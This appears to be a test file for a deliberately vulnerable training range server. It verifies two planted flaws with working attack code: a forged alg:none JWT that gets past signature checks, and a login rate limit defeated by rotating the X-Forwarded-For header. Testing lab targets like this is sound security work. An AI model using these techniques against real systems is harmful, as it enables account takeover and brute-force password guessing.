import test, { before, after } from 'node:test';
import assert from 'node:assert/strict';
import type { Server } from 'node:http';
import type { AddressInfo } from 'node:net';
import { checkJwtAlgNone, checkLoginBruteforce, type Transport } from '../../src/lib/range-runtime/exploitChecks';
// eslint-disable-next-line @typescript-eslint/no-require-imports
const { openDb } = require('../../range-target/db.js');
// eslint-disable-next-line @typescript-eslint/no-require-imports
const { createApp } = require('../../range-target/server.js');

let server: Server;
let base = '';

before(async () => {
  const db = openDb(':memory:');
  server = createApp(db).listen(0, '127.0.0.1');
  await new Promise((r) => server.once('listening', r));
  base = `http://127.0.0.1:${(server.address() as AddressInfo).port}`;
});
after(() => { server.close(); });

async function call(method: string, path: string, body?: unknown, cookie?: string, authHeader?: string) {
  const res = await fetch(base + path, {
    method,
    headers: { 'content-type': 'application/json', ...(cookie ? { cookie } : {}), ...(authHeader ? { authorization: authHeader } : {}) },
    body: body === undefined ? undefined : JSON.stringify(body),
  });
  const text = await res.text();
  let json: any = null;
  try { json = JSON.parse(text); } catch { /* html */ }
  return { status: res.status, json, text, cookie: (res.headers.get('set-cookie') || '').split(';')[0] };
}
const transport: Transport = (method, path, body, cookie, authHeader) => call(method, path, body, cookie, authHeader);
const b64url = (s: string) => Buffer.from(s).toString('base64').replace(/\+/g, '-').replace(/\//g, '_').replace(/=+$/, '');

test('recon: /status and /internal/api/health-detailed are discoverable and harmless', async () => {
  const s = await call('GET', '/status');
  assert.equal(s.status, 200);
  assert.equal(s.json.service, 'fintechcorp.local');
  assert.ok(Number.isInteger(s.json.uptimeSeconds));
  const h = await call('GET', '/internal/api/health-detailed');
  assert.equal(h.status, 200);
  assert.equal(h.json.ok, true);
});

test('vuln 5: a legitimate login also issues a working JWT for the Bearer auth path', async () => {
  const r = await call('POST', '/login', { username: 'guest', password: 'guest' });
  assert.equal(r.status, 200);
  assert.ok(typeof r.json.token === 'string' && r.json.token.split('.').length === 3);
  const me = await call('GET', '/account/3', undefined, undefined, `Bearer ${r.json.token}`);
  assert.equal(me.status, 200);
  assert.equal(me.json.owner_username, 'guest');
});

test('vuln 5: alg:none forged token bypasses signature verification entirely', async () => {
  assert.equal((await checkJwtAlgNone(transport)).landed, true, 'shared check agrees');
  const header = b64url(JSON.stringify({ alg: 'none', typ: 'JWT' }));
  const payload = b64url(JSON.stringify({ username: 'guest', role: 'customer', accountId: 3 }));
  const forged = `${header}.${payload}.`;
  const r = await call('GET', '/account/3', undefined, undefined, `Bearer ${forged}`);
  assert.equal(r.status, 200);
  assert.equal(r.json.owner_username, 'guest');
  // No valid signature was ever presented; the request would fail without the alg:none bypass.
  assert.equal((await call('GET', '/account/3')).status, 401);
});

test('vuln 5: a token signed with the wrong secret is rejected (not a totally open bypass)', async () => {
  const header = b64url(JSON.stringify({ alg: 'HS256', typ: 'JWT' }));
  const payload = b64url(JSON.stringify({ username: 'guest', role: 'customer', accountId: 3 }));
  const crypto = require('node:crypto');
  const sig = Buffer.from(crypto.createHmac('sha256', 'not-the-real-secret').update(`${header}.${payload}`).digest())
    .toString('base64').replace(/\+/g, '-').replace(/\//g, '_').replace(/=+$/, '');
  const r = await call('GET', '/account/3', undefined, undefined, `Bearer ${header}.${payload}.${sig}`);
  assert.equal(r.status, 401);
});

test('vuln 6: login rate limit is per X-Forwarded-For header and trivially bypassed', async () => {
  assert.equal((await checkLoginBruteforce(transport)).landed, true, 'shared check agrees');
  // Six failed attempts under one spoofed header would normally trip LOGIN_RATE_LIMIT (5), but varying
  // the header every time keeps every attempt counted as "first" for its own bucket.
  for (let i = 0; i < 6; i++) {
    const res = await fetch(base + '/login', {
      method: 'POST',
      headers: { 'content-type': 'application/json', 'x-forwarded-for': `10.0.0.${i}` },
      body: JSON.stringify({ username: 'guest', password: 'wrong' }),
    });
    assert.equal(res.status, 400, 'never rate-limited because each header value is fresh');
  }
  const ok = await call('POST', '/login', { username: 'guest', password: 'guest' });
  assert.equal(ok.status, 200);
});
